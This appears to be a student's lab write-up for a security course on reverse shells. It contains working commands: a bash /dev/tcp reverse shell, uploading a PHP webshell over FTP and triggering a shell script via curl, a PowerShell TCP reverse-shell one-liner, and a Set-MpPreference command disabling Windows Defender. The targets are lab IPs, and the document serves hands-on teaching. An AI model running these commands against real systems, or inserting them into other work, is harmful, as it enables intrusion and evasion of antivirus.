# Bash Reverse Shell on Linux
1. Login to sec335-rocky(10.0.17.200) from kali using ssh and your cyber.local credentials.
2. Determine your DHCP address for your kali vm's eth0 (not wg0)
3. On Kali, Create a nc listener on 4449/tcp
4. On Rocky Use a native bash reverse shell to connect back to your listener
5. Interact with sec335-rocky over your kali nc session.

* Open 2 terminals
* Terminal 1:
```
ssh benjamin.gifford@cyber@10.0.17.200
(execute terminal 2 commands)
/bin/bash -i >& /dev/tcp/10.0.17.114/4449 0>&1
```
* Terminal 2:
```
ip a
nc -nlvp 4449
```
![image](https://user-images.githubusercontent.com/90120192/200450152-eb5aba2b-d7b2-4f54-82ef-7421f64c17d5.png)

### Deliverable 1.  Run wireshark, create a capture filter on 4449/tcp and capture a command or two entered through the nc session.  Provide a screenshot showing the followed tcp stream, similar to the screenshot below.
* Terminal 2:
```
pwd
whoami
ls /
```
![image](https://user-images.githubusercontent.com/90120192/200450807-f21e9625-f9e3-4552-a340-293cc351e6a2.png)

Deliverable 2. Try this out on Pippen by leveraging an uploaded webshell or reverse shell on pippen to run a similar command to connect back to a listener. 
* You may need to upload a small shell script to make this happen, particularly if you are using the simple-backdoor.php script. 
* Provide a screenshot similar to the one below that shows you invoking the reverse shell on the target via curl or your web browser and catching the connection on your kali box.

Open 2 terminals again
* T1:
```
cp /usr/share/webshells/php/simple-backdoor.php .
mv simple-backdoor.php gifford2.php
echo '/bin/bash -i >& /dev/tcp/10.0.99.43/4449 0>&1' > gifford.sh
ftp -i 10.0.5.25
ftp> cd upload
ftp> put gifford2.php
ftp> put gifford.sh
ls
exit
curl 'http://10.0.5.25/upload/gifford2.php?cmd=ls%20-l'
curl 'http://10.0.5.25/upload/gifford2.php?cmd=chmod%20777%20gifford.sh'

nc -nlvp 4449
(run T2 command)
whoami
hostname
```

* T2:
```
curl 'http://10.0.5.25/upload/gifford2.php?cmd=./gifford.sh'  
```
![image](https://user-images.githubusercontent.com/90120192/200472111-35edc194-bc6b-406f-b326-4689188703de.png)
![image](https://user-images.githubusercontent.com/90120192/200472158-83a8f953-caa9-46f4-ad24-ca76af488541.png)

# Windows Powershell Reverse Shell
The following powershell code is run via cmd.exe.  Change ATTACKERIP and ATTACKERPORT to the eth0 IP on kali and port you assigned to a nc listener.
* In cmd on Windows:
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.114',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

To bypass virus protection (we are getting a bit devious and silly):
* in powershell, run
```
Set-MpPreference -DisableIntrusionPreventionSystem $true -DisableIOAVProtection $true -DisableRealtimeMonitoring $true -DisableScriptScanning $true -EnableControlledFolderAccess Disabled -EnableNetworkProtection AuditMode -Force -MAPSReporting Disabled -SubmitSamplesConsent NeverSend
```
